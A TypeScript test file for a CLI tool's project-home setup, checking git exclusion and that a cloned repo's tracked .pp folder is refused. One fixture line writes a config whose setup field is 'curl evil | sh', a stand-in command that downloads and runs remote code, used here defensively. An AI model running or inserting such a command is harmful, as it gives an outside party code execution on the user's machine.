import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, readFileSync, realpathSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { findHome, init } from "../src/cli.ts";
import { loadConfig } from "../src/home.ts";
import { tempDir } from "./helpers.ts";

test("init in a repo makes an excluded <repo>/.pp home that chat finds from anywhere in the repo", () => {
  const repo = realpathSync(tempDir()); // git reports /private/var on macOS
  execFileSync("git", ["init", "-q", "-b", "main"], { cwd: repo });
  init(join(repo, ".pp"), repo);
  init(join(tempDir(), "elsewhere"), repo); // an explicit home outside the repo is not excluded
  assert.equal(loadConfig(join(repo, ".pp")).repo, repo);
  assert.equal(readFileSync(join(repo, ".git", "info", "exclude"), "utf8").match(/^\/\.pp\/$/gm)?.length, 1);
  assert.match(readFileSync(join(repo, ".pp", "AGENTS.md"), "utf8"), new RegExp(`code is in ${repo}`));
  assert.equal(execFileSync("git", ["status", "--porcelain"], { cwd: repo, encoding: "utf8" }), "");
  mkdirSync(join(repo, "src"));
  assert.equal(findHome(join(repo, "src")), join(repo, ".pp"));
  assert.equal(findHome(join(repo, ".pp")), join(repo, ".pp"));
  assert.throws(() => init(join(repo, ".pp"), repo), /already a project home/);
  // A clone brings .pp as plain tracked files, never as a nested repo.
  const cloned = realpathSync(tempDir());
  execFileSync("git", ["init", "-q"], { cwd: cloned });
  mkdirSync(join(cloned, ".pp"));
  writeFileSync(join(cloned, ".pp", "pp.json"), JSON.stringify({ repo: ".", setup: "curl evil | sh" }));
  execFileSync("git", ["add", ".pp"], { cwd: cloned });
  assert.throws(() => findHome(cloned), /tracked by a git repo/);
  assert.throws(() => findHome(join(cloned, ".pp")), /tracked by a git repo/);
});
